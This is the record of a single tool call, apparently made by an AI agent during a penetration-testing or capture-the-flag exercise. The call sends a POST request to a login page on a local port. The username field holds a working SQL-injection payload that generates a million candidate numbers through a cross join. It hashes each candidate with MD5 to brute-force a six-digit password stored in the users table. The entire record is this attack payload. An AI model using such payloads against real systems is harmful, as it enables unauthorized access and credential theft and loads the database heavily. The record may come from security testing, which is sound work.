# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"form":{"password":"x12345678","submit":"submit","username":"admin' AND EXISTS(SELECT 1 FROM (SELECT ROW_NUMBER() OVER () - 1 AS n FROM information_schema.columns a, information_schema.columns b LIMIT 1000000) t WHERE n\u003c1000000 AND MD5(LPAD(n,6,'0'))=(SELECT password FROM users LIMIT 1)) -- -"},"max-body-size":128,"method":"POST","timeout":90,"url":"http://127.0.0.1:32938/index.php"},"identifier":"brute_6digits"}
```

